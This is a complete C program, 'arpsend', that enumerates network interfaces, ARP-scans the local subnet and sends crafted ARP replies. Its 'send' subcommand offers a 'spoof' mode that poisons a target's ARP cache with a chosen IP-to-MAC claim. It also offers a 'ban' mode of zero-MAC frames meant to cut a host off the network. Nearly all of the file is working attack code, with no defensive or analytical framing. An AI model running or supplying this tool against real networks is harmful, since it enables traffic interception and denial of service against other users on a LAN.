// SPDX-License-Identifier: GPL-2.0-only
/*
 * arpsend - craft ARP replies and scan IPv4 subnets on a given interface
 *
 * Subcommands:
 *   interfaces                list all interfaces as JSON
 *   info <iface>              interface details (ip/prefix/mac/gateway) as JSON
 *   scan <iface>              ARP-scan the subnet of <iface>, JSON result
 *   send [options]            send crafted ARP replies
 *
 * send options:
 *   --iface <name>            outgoing interface
 *   --src-ip <ip>             sender protocol address to claim (spa)
 *   --src-mac <mac>           sender hardware address to claim (sha)
 *   --dst-ip <ip>             target protocol address (tpa)
 *   --dst-mac <mac>           target hardware address (tha) and ethernet dest
 *   --mode spoof|ban          spoof (default) or ban
 *   --count <n>               spoof: number of replies (default 1)
 *   --duration <sec>          ban: seconds of zero-dst-mac frames (default 5)
 *   --interval <sec>          delay between frames (default 1)
 *   --zero-sha                ban: also zero the claimed source MAC
 *
 * Requires CAP_NET_RAW (i.e. root).
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdbool.h>
#include <unistd.h>
#include <errno.h>
#include <time.h>
#include <ifaddrs.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <sys/select.h>
#include <net/if.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>

#ifndef ARPHRD_ETHER
#define ARPHRD_ETHER	1
#endif
#ifndef ARPOP_REQUEST
#define ARPOP_REQUEST	1
#endif
#ifndef ARPOP_REPLY
#define ARPOP_REPLY	2
#endif

#define MAX_IFACES		64
#define MAX_SCAN_HOSTS		4096
#define SCAN_ROUND_MS		1200
#define RESOLVE_TIMEOUT_MS	3000
#define BAN_MAX_SECONDS		20

struct arp_pkt {
	uint16_t ar_hrd;
	uint16_t ar_pro;
	uint8_t  ar_hln;
	uint8_t  ar_pln;
	uint16_t ar_op;
	uint8_t  ar_sha[6];
	uint8_t  ar_spa[4];
	uint8_t  ar_tha[6];
	uint8_t  ar_tpa[4];
} __attribute__((packed));

struct iface_info {
	char name[IFNAMSIZ];
	uint8_t mac[6];
	bool has_mac;
	uint32_t ip;
	int prefix;
	bool has_ip;
	uint32_t gw;
	bool has_gw;
	uint8_t gw_mac[6];
	bool has_gw_mac;
};

struct host {
	uint32_t ip;
	uint8_t mac[6];
};

static long now_ms(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (long)ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

static int parse_mac(const char *s, uint8_t mac[6])
{
	unsigned int v[6];
	int i;

	if (!s || sscanf(s, "%x:%x:%x:%x:%x:%x",
	                  &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6)
		return -1;

	for (i = 0; i < 6; i++) {
		if (v[i] > 0xff)
			return -1;
		mac[i] = (uint8_t)v[i];
	}

	return 0;
}

static void format_mac(const uint8_t mac[6], char *buf, size_t len)
{
	snprintf(buf, len, "%02x:%02x:%02x:%02x:%02x:%02x",
	         mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

static int parse_ip(const char *s, uint32_t *ip)
{
	struct in_addr a;

	if (!s || inet_pton(AF_INET, s, &a) != 1)
		return -1;

	*ip = a.s_addr;
	return 0;
}

static void format_ip(uint32_t ip, char *buf, size_t len)
{
	struct in_addr a = { .s_addr = ip };

	if (!inet_ntop(AF_INET, &a, buf, len))
		snprintf(buf, len, "0.0.0.0");
}

static void json_string(const char *s)
{
	putchar('"');

	for (; s && *s; s++) {
		if (*s == '"' || *s == '\\')
			printf("\\%c", *s);
		else if ((unsigned char)*s < 0x20)
			printf("\\u%04x", (unsigned char)*s);
		else
			putchar(*s);
	}

	putchar('"');
}

static int iface_mac(const char *name, uint8_t mac[6])
{
	struct ifreq ifr;
	int fd, ret = -1;

	fd = socket(AF_INET, SOCK_DGRAM, 0);
	if (fd < 0)
		return -1;

	memset(&ifr, 0, sizeof(ifr));
	strncpy(ifr.ifr_name, name, IFNAMSIZ - 1);

	if (ioctl(fd, SIOCGIFHWADDR, &ifr) == 0) {
		memcpy(mac, ifr.ifr_hwaddr.sa_data, 6);
		ret = 0;
	}

	close(fd);
	return ret;
}

static int iface_ipv4(const char *name, uint32_t *ip, int *prefix)
{
	struct ifaddrs *ifa, *p;
	int ret = -1;

	if (getifaddrs(&ifa) < 0)
		return -1;

	for (p = ifa; p; p = p->ifa_next) {
		struct sockaddr_in *sin;
		uint32_t mask;
		int bits = 0;

		if (!p->ifa_addr || p->ifa_addr->sa_family != AF_INET)
			continue;
		if (strcmp(p->ifa_name, name) != 0)
			continue;

		sin = (struct sockaddr_in *)p->ifa_addr;
		*ip = sin->sin_addr.s_addr;

		mask = 0;
		if (p->ifa_netmask)
			mask = ((struct sockaddr_in *)p->ifa_netmask)->sin_addr.s_addr;

		mask = ntohl(mask);
		while (bits < 32 && (mask & 0x80000000u)) {
			bits++;
			mask <<= 1;
		}

		*prefix = bits;
		ret = 0;
		break;
	}

	freeifaddrs(ifa);
	return ret;
}

static int iface_gateway(const char *name, uint32_t *gw)
{
	FILE *fp;
	char line[512];
	unsigned long best = ~0ul;
	int ret = -1;

	fp = fopen("/proc/net/route", "r");
	if (!fp)
		return -1;

	if (!fgets(line, sizeof(line), fp)) {
		fclose(fp);
		return -1;
	}

	while (fgets(line, sizeof(line), fp)) {
		char dev[IFNAMSIZ + 1];
		unsigned long dest, gateway, flags, metric;

		if (sscanf(line, "%16s %lx %lx %lx %*u %*u %lu",
		           dev, &dest, &gateway, &flags, &metric) != 5)
			continue;

		if (strcmp(dev, name) != 0)
			continue;
		if (dest != 0)
			continue;
		if (!(flags & 0x2))	/* RTF_GATEWAY */
			continue;

		if (metric < best) {
			best = metric;
			*gw = (uint32_t)gateway;
			ret = 0;
		}
	}

	fclose(fp);
	return ret;
}

static int arp_cache_lookup(uint32_t ip, const char *ifname, uint8_t mac[6])
{
	FILE *fp;
	char line[512], ips[64];
	uint8_t fallback[6];
	bool have_fallback = false;

	fp = fopen("/proc/net/arp", "r");
	if (!fp)
		return -1;

	format_ip(ip, ips, sizeof(ips));

	if (!fgets(line, sizeof(line), fp)) {
		fclose(fp);
		return -1;
	}

	while (fgets(line, sizeof(line), fp)) {
		char addr[64], hw[64], mask[64], dev[64];
		unsigned int type, flags;
		uint8_t m[6];

		if (sscanf(line, "%63s %x %x %63s %63s %63s",
		           addr, &type, &flags, hw, mask, dev) != 6)
			continue;

		if (strcmp(addr, ips) != 0 || !(flags & 0x2))	/* ATF_COM */
			continue;

		if (parse_mac(hw, m) < 0)
			continue;

		if (ifname && strcmp(dev, ifname) == 0) {
			memcpy(mac, m, 6);
			fclose(fp);
			return 0;
		}

		memcpy(fallback, m, 6);
		have_fallback = true;
	}

	fclose(fp);

	if (have_fallback) {
		memcpy(mac, fallback, 6);
		return 0;
	}

	return -1;
}

static int open_recv_socket(const char *ifname)
{
	struct sockaddr_ll sll;
	int fd;

	fd = socket(AF_PACKET, SOCK_DGRAM | SOCK_NONBLOCK, htons(ETH_P_ARP));
	if (fd < 0)
		return -1;

	memset(&sll, 0, sizeof(sll));
	sll.sll_family = AF_PACKET;
	sll.sll_protocol = htons(ETH_P_ARP);
	sll.sll_ifindex = if_nametoindex(ifname);

	if (bind(fd, (struct sockaddr *)&sll, sizeof(sll)) < 0) {
		close(fd);
		return -1;
	}

	return fd;
}

static int send_frame(int fd, int ifindex, const uint8_t eth_dst[6],
                      const uint8_t eth_src[6], uint16_t op,
                      const uint8_t sha[6], uint32_t spa,
                      const uint8_t tha[6], uint32_t tpa)
{
	uint8_t buf[sizeof(struct ethhdr) + sizeof(struct arp_pkt)];
	struct ethhdr *eth = (struct ethhdr *)buf;
	struct arp_pkt *arp = (struct arp_pkt *)(buf + sizeof(struct ethhdr));
	struct sockaddr_ll sll;

	memset(buf, 0, sizeof(buf));

	memcpy(eth->h_dest, eth_dst, 6);
	memcpy(eth->h_source, eth_src, 6);
	eth->h_proto = htons(ETH_P_ARP);

	arp->ar_hrd = htons(ARPHRD_ETHER);
	arp->ar_pro = htons(ETH_P_IP);
	arp->ar_hln = 6;
	arp->ar_pln = 4;
	arp->ar_op = htons(op);
	memcpy(arp->ar_sha, sha, 6);
	memcpy(arp->ar_spa, &spa, 4);
	memcpy(arp->ar_tha, tha, 6);
	memcpy(arp->ar_tpa, &tpa, 4);

	memset(&sll, 0, sizeof(sll));
	sll.sll_family = AF_PACKET;
	sll.sll_protocol = htons(ETH_P_ARP);
	sll.sll_ifindex = ifindex;
	sll.sll_halen = 6;
	memcpy(sll.sll_addr, eth_dst, 6);

	return sendto(fd, buf, sizeof(buf), 0, (struct sockaddr *)&sll, sizeof(sll));
}

static int send_request(int fd, int ifindex, const uint8_t sha[6],
                        uint32_t spa, uint32_t tpa)
{
	static const uint8_t bcast[6] = { 0xff, 0xff, 0xff, 0xff, 0xff, 0xff };
	struct arp_pkt arp;
	struct sockaddr_ll sll;

	memset(&arp, 0, sizeof(arp));
	arp.ar_hrd = htons(ARPHRD_ETHER);
	arp.ar_pro = htons(ETH_P_IP);
	arp.ar_hln = 6;
	arp.ar_pln = 4;
	arp.ar_op = htons(ARPOP_REQUEST);
	memcpy(arp.ar_sha, sha, 6);
	memcpy(arp.ar_spa, &spa, 4);
	memcpy(arp.ar_tpa, &tpa, 4);

	memset(&sll, 0, sizeof(sll));
	sll.sll_family = AF_PACKET;
	sll.sll_protocol = htons(ETH_P_ARP);
	sll.sll_ifindex = ifindex;
	sll.sll_halen = 6;
	memcpy(sll.sll_addr, bcast, 6);

	return sendto(fd, &arp, sizeof(arp), 0, (struct sockaddr *)&sll, sizeof(sll));
}

static int recv_reply(int fd, uint32_t *spa, uint8_t sha[6])
{
	uint8_t buf[256];
	struct sockaddr_ll sll;
	socklen_t slen = sizeof(sll);
	struct arp_pkt *arp = (struct arp_pkt *)buf;
	ssize_t n;

	n = recvfrom(fd, buf, sizeof(buf), 0, (struct sockaddr *)&sll, &slen);
	if (n < (ssize_t)sizeof(*arp))
		return -1;

	if (ntohs(arp->ar_hrd) != ARPHRD_ETHER ||
	    ntohs(arp->ar_pro) != ETH_P_IP ||
	    arp->ar_hln != 6 || arp->ar_pln != 4 ||
	    ntohs(arp->ar_op) != ARPOP_REPLY)
		return -1;

	memcpy(spa, arp->ar_spa, 4);
	memcpy(sha, arp->ar_sha, 6);
	return 0;
}

static int resolve_mac(const char *ifname, uint32_t ip, uint8_t mac[6],
                       int timeout_ms)
{
	int ifindex, rfd, sfd, ret = -1;
	uint8_t hw[6];
	uint32_t myip;
	int prefix;
	long end, next;

	if (arp_cache_lookup(ip, ifname, mac) == 0)
		return 0;

	ifindex = if_nametoindex(ifname);
	if (!ifindex || iface_mac(ifname, hw) < 0 ||
	    iface_ipv4(ifname, &myip, &prefix) < 0)
		return -1;

	rfd = open_recv_socket(ifname);
	sfd = socket(AF_PACKET, SOCK_DGRAM, htons(ETH_P_ARP));
	if (rfd < 0 || sfd < 0) {
		if (rfd >= 0)
			close(rfd);
		if (sfd >= 0)
			close(sfd);
		return -1;
	}

	end = now_ms() + timeout_ms;
	next = 0;

	while (now_ms() < end) {
		fd_set rfds;
		struct timeval tv = { 0, 100000 };

		if (now_ms() >= next) {
			send_request(sfd, ifindex, hw, myip, ip);
			next = now_ms() + 500;
		}

		FD_ZERO(&rfds);
		FD_SET(rfd, &rfds);

		if (select(rfd + 1, &rfds, NULL, NULL, &tv) > 0) {
			uint32_t rspa;
			uint8_t rsha[6];

			while (recv_reply(rfd, &rspa, rsha) == 0) {
				if (rspa == ip) {
					memcpy(mac, rsha, 6);
					ret = 0;
					goto out;
				}
			}
		}
	}

out:
	close(rfd);
	close(sfd);
	return ret;
}

static void fill_iface_info(struct iface_info *info, const char *name, bool resolve)
{
	memset(info, 0, sizeof(*info));
	snprintf(info->name, sizeof(info->name), "%s", name);

	info->has_mac = (iface_mac(name, info->mac) == 0);
	info->has_ip  = (iface_ipv4(name, &info->ip, &info->prefix) == 0);
	info->has_gw  = (iface_gateway(name, &info->gw) == 0);

	if (info->has_gw) {
		if (resolve)
			info->has_gw_mac = (resolve_mac(name, info->gw, info->gw_mac,
			                                RESOLVE_TIMEOUT_MS) == 0);
		else
			info->has_gw_mac = (arp_cache_lookup(info->gw, name,
			                                     info->gw_mac) == 0);
	}
}

static void print_iface_json(const struct iface_info *i)
{
	char ipbuf[64] = "", macbuf[32] = "", gwbuf[64] = "", gwmac[32] = "";

	if (i->has_ip)
		format_ip(i->ip, ipbuf, sizeof(ipbuf));
	if (i->has_mac)
		format_mac(i->mac, macbuf, sizeof(macbuf));
	if (i->has_gw)
		format_ip(i->gw, gwbuf, sizeof(gwbuf));
	if (i->has_gw_mac)
		format_mac(i->gw_mac, gwmac, sizeof(gwmac));

	printf("{\"name\":");
	json_string(i->name);
	printf(",\"mac\":");
	json_string(macbuf);
	printf(",\"ip\":");
	json_string(ipbuf);
	printf(",\"prefix\":%d", i->has_ip ? i->prefix : 0);
	printf(",\"gateway\":");
	json_string(gwbuf);
	printf(",\"gateway_mac\":");
	json_string(gwmac);
	putchar('}');
}

static int cmd_interfaces(void)
{
	struct ifaddrs *ifa, *p;
	char names[MAX_IFACES][IFNAMSIZ];
	int n = 0, i;

	if (getifaddrs(&ifa) < 0) {
		perror("getifaddrs");
		return 1;
	}

	for (p = ifa; p; p = p->ifa_next) {
		bool seen = false;

		if (!p->ifa_name || !strcmp(p->ifa_name, "lo"))
			continue;

		for (i = 0; i < n; i++)
			if (!strcmp(names[i], p->ifa_name)) {
				seen = true;
				break;
			}

		if (!seen && n < MAX_IFACES)
			snprintf(names[n++], IFNAMSIZ, "%s", p->ifa_name);
	}

	freeifaddrs(ifa);

	putchar('[');
	for (i = 0; i < n; i++) {
		struct iface_info info;

		fill_iface_info(&info, names[i], false);

		if (i)
			putchar(',');
		print_iface_json(&info);
	}
	printf("]\n");

	return 0;
}

static int cmd_info(const char *ifname)
{
	struct iface_info info;

	if (!ifname) {
		fprintf(stderr, "missing interface name\n");
		return 1;
	}

	if (!if_nametoindex(ifname)) {
		fprintf(stderr, "interface %s does not exist\n", ifname);
		return 1;
	}

	fill_iface_info(&info, ifname, true);
	print_iface_json(&info);
	putchar('\n');

	return 0;
}

static int host_find(const struct host *hosts, int n, uint32_t ip)
{
	int i;

	for (i = 0; i < n; i++)
		if (hosts[i].ip == ip)
			return i;

	return -1;
}

static int host_cmp(const void *a, const void *b)
{
	const struct host *ha = a;
	const struct host *hb = b;
	uint32_t ia = ntohl(ha->ip);
	uint32_t ib = ntohl(hb->ip);

	return (ia > ib) - (ia < ib);
}

static void collect_replies(int fd, struct host *hosts, int *nhosts, long ms)
{
	long end = now_ms() + ms;

	while (now_ms() < end) {
		fd_set rfds;
		long remain = end - now_ms();
		struct timeval tv;

		if (remain <= 0)
			break;

		tv.tv_sec = remain / 1000;
		tv.tv_usec = (remain % 1000) * 1000;

		FD_ZERO(&rfds);
		FD_SET(fd, &rfds);

		if (select(fd + 1, &rfds, NULL, NULL, &tv) <= 0)
			continue;

		for (;;) {
			uint32_t spa;
			uint8_t sha[6];

			if (recv_reply(fd, &spa, sha) < 0)
				break;

			if (*nhosts < MAX_SCAN_HOSTS &&
			    host_find(hosts, *nhosts, spa) < 0) {
				hosts[*nhosts].ip = spa;
				memcpy(hosts[*nhosts].mac, sha, 6);
				(*nhosts)++;
			}
		}
	}
}

static int cmd_scan(const char *ifname)
{
	uint32_t ip, hostip, mask, net, bcast, first, last, a;
	int prefix, ifindex, rfd, sfd, ntargets = 0, nhosts = 0, round, i;
	uint8_t hw[6];
	uint32_t *targets;
	struct host *hosts;

	if (!ifname) {
		fprintf(stderr, "missing interface name\n");
		return 1;
	}

	if (iface_ipv4(ifname, &ip, &prefix) < 0) {
		fprintf(stderr, "interface %s has no IPv4 address\n", ifname);
		return 1;
	}

	if (iface_mac(ifname, hw) < 0) {
		fprintf(stderr, "cannot read MAC address of %s\n", ifname);
		return 1;
	}

	ifindex = if_nametoindex(ifname);
	if (!ifindex) {
		fprintf(stderr, "interface %s does not exist\n", ifname);
		return 1;
	}

	hostip = ntohl(ip);
	mask = prefix ? (0xffffffffu << (32 - prefix)) : 0;
	net = hostip & mask;
	bcast = net | ~mask;

	if (prefix >= 31) {
		first = net;
		last = bcast;
	} else {
		first = net + 1;
		last = bcast - 1;
	}

	if (last < first) {
		printf("[]\n");
		return 0;
	}

	if ((uint64_t)(last - first) + 1 > MAX_SCAN_HOSTS) {
		fprintf(stderr, "subnet too large, scanning the first %d addresses\n",
		        MAX_SCAN_HOSTS);
		last = first + MAX_SCAN_HOSTS - 1;
	}

	targets = calloc(MAX_SCAN_HOSTS, sizeof(*targets));
	hosts = calloc(MAX_SCAN_HOSTS, sizeof(*hosts));
	if (!targets || !hosts) {
		fprintf(stderr, "out of memory\n");
		free(targets);
		free(hosts);
		return 1;
	}

	for (a = first; a <= last; a++) {
		if (a != hostip)
			targets[ntargets++] = a;

		if (a == 0xffffffffu)
			break;
	}

	rfd = open_recv_socket(ifname);
	sfd = socket(AF_PACKET, SOCK_DGRAM, htons(ETH_P_ARP));

	if (rfd < 0 || sfd < 0) {
		perror("socket");
		if (rfd >= 0)
			close(rfd);
		if (sfd >= 0)
			close(sfd);
		free(targets);
		free(hosts);
		return 1;
	}

	for (round = 0; round < 2; round++) {
		for (i = 0; i < ntargets; i++) {
			uint32_t tip = htonl(targets[i]);

			if (round > 0 && host_find(hosts, nhosts, tip) >= 0)
				continue;

			send_request(sfd, ifindex, hw, ip, tip);
			usleep(500);
		}

		collect_replies(rfd, hosts, &nhosts, SCAN_ROUND_MS);
	}

	close(rfd);
	close(sfd);

	qsort(hosts, nhosts, sizeof(*hosts), host_cmp);

	putchar('[');
	for (i = 0; i < nhosts; i++) {
		char ips[32], macs[20];

		format_ip(hosts[i].ip, ips, sizeof(ips));
		format_mac(hosts[i].mac, macs, sizeof(macs));

		if (i)
			putchar(',');
		printf("{\"ip\":\"%s\",\"mac\":\"%s\"}", ips, macs);
	}
	printf("]\n");

	free(targets);
	free(hosts);

	return 0;
}

static const char *opt_value(int argc, char **argv, const char *name)
{
	int i;

	for (i = 0; i + 1 < argc; i++)
		if (!strcmp(argv[i], name))
			return argv[i + 1];

	return NULL;
}

static bool opt_flag(int argc, char **argv, const char *name)
{
	int i;

	for (i = 0; i < argc; i++)
		if (!strcmp(argv[i], name))
			return true;

	return false;
}

static int cmd_send(int argc, char **argv)
{
	const char *ifname = opt_value(argc, argv, "--iface");
	const char *src_ip_s = opt_value(argc, argv, "--src-ip");
	const char *src_mac_s = opt_value(argc, argv, "--src-mac");
	const char *dst_ip_s = opt_value(argc, argv, "--dst-ip");
	const char *dst_mac_s = opt_value(argc, argv, "--dst-mac");
	const char *mode_s = opt_value(argc, argv, "--mode");
	const char *count_s = opt_value(argc, argv, "--count");
	const char *duration_s = opt_value(argc, argv, "--duration");
	const char *interval_s = opt_value(argc, argv, "--interval");
	bool zero_sha = opt_flag(argc, argv, "--zero-sha");
	uint8_t src_mac[6], dst_mac[6], zero[6] = { 0 };
	uint32_t src_ip, dst_ip;
	int ifindex, fd, interval, count, duration, i;
	bool ban;

	if (!ifname || !src_ip_s || !src_mac_s || !dst_ip_s || !dst_mac_s) {
		fprintf(stderr, "missing required option (see --help)\n");
		return 1;
	}

	if (parse_ip(src_ip_s, &src_ip) < 0) {
		fprintf(stderr, "invalid --src-ip\n");
		return 1;
	}
	if (parse_ip(dst_ip_s, &dst_ip) < 0) {
		fprintf(stderr, "invalid --dst-ip\n");
		return 1;
	}
	if (parse_mac(src_mac_s, src_mac) < 0) {
		fprintf(stderr, "invalid --src-mac\n");
		return 1;
	}
	if (parse_mac(dst_mac_s, dst_mac) < 0) {
		fprintf(stderr, "invalid --dst-mac\n");
		return 1;
	}

	ifindex = if_nametoindex(ifname);
	if (!ifindex) {
		fprintf(stderr, "interface %s does not exist\n", ifname);
		return 1;
	}

	interval = interval_s ? atoi(interval_s) : 1;
	if (interval < 1)
		interval = 1;
	if (interval > 10)
		interval = 10;

	count = count_s ? atoi(count_s) : 1;
	if (count < 1)
		count = 1;
	if (count > 100)
		count = 100;

	duration = duration_s ? atoi(duration_s) : 5;
	if (duration < 1)
		duration = 1;
	if (duration > BAN_MAX_SECONDS)
		duration = BAN_MAX_SECONDS;

	ban = (mode_s && !strcmp(mode_s, "ban"));

	if (ban && (long)duration * interval > BAN_MAX_SECONDS) {
		duration = BAN_MAX_SECONDS / interval;
		if (duration < 1)
			duration = 1;
		fprintf(stderr, "duration reduced to %d second(s)\n", duration);
	}

	fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
	if (fd < 0) {
		perror("socket");
		return 1;
	}

	printf("interface: %s\n", ifname);
	printf("mode: %s\n", ban ? "ban" : "spoof");
	printf("claim: %s is at %s\n", src_ip_s, src_mac_s);
	printf("target: %s / %s\n", dst_ip_s, dst_mac_s);

	if (ban) {
		printf("phase 1: %d frame(s), ethernet destination 00:00:00:00:00:00\n",
		       duration);

		for (i = 0; i < duration; i++) {
			uint8_t sha[6];

			memcpy(sha, zero_sha ? zero : src_mac, 6);

			if (send_frame(fd, ifindex, zero, src_mac, ARPOP_REPLY,
			               sha, src_ip, zero, dst_ip) < 0) {
				fprintf(stderr, "send failed: %s\n", strerror(errno));
				close(fd);
				return 1;
			}

			printf("[%d/%d] sent\n", i + 1, duration);
			fflush(stdout);
			sleep(interval);
		}

		printf("phase 2: final frame to %s\n", dst_mac_s);

		if (send_frame(fd, ifindex, dst_mac, src_mac, ARPOP_REPLY,
		               src_mac, src_ip, dst_mac, dst_ip) < 0) {
			fprintf(stderr, "send failed: %s\n", strerror(errno));
			close(fd);
			return 1;
		}
	} else {
		for (i = 0; i < count; i++) {
			if (send_frame(fd, ifindex, dst_mac, src_mac, ARPOP_REPLY,
			               src_mac, src_ip, dst_mac, dst_ip) < 0) {
				fprintf(stderr, "send failed: %s\n", strerror(errno));
				close(fd);
				return 1;
			}

			printf("[%d/%d] sent\n", i + 1, count);
			fflush(stdout);

			if (i + 1 < count)
				sleep(interval);
		}
	}

	close(fd);
	printf("done\n");

	return 0;
}

static void usage(const char *prog)
{
	fprintf(stderr,
	        "Usage:\n"
	        "  %s interfaces\n"
	        "  %s info <iface>\n"
	        "  %s scan <iface>\n"
	        "  %s send --iface IF --src-ip IP --src-mac MAC --dst-ip IP --dst-mac MAC\n"
	        "            [--mode spoof|ban] [--count N] [--duration SEC]\n"
	        "            [--interval SEC] [--zero-sha]\n",
	        prog, prog, prog, prog);
}

int main(int argc, char **argv)
{
	setvbuf(stdout, NULL, _IOLBF, 0);

	if (argc < 2) {
		usage(argv[0]);
		return 1;
	}

	if (!strcmp(argv[1], "interfaces"))
		return cmd_interfaces();

	if (!strcmp(argv[1], "info"))
		return cmd_info(argc > 2 ? argv[2] : NULL);

	if (!strcmp(argv[1], "scan"))
		return cmd_scan(argc > 2 ? argv[2] : NULL);

	if (!strcmp(argv[1], "send"))
		return cmd_send(argc - 2, argv + 2);

	if (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help")) {
		usage(argv[0]);
		return 0;
	}

	usage(argv[0]);
	return 1;
}
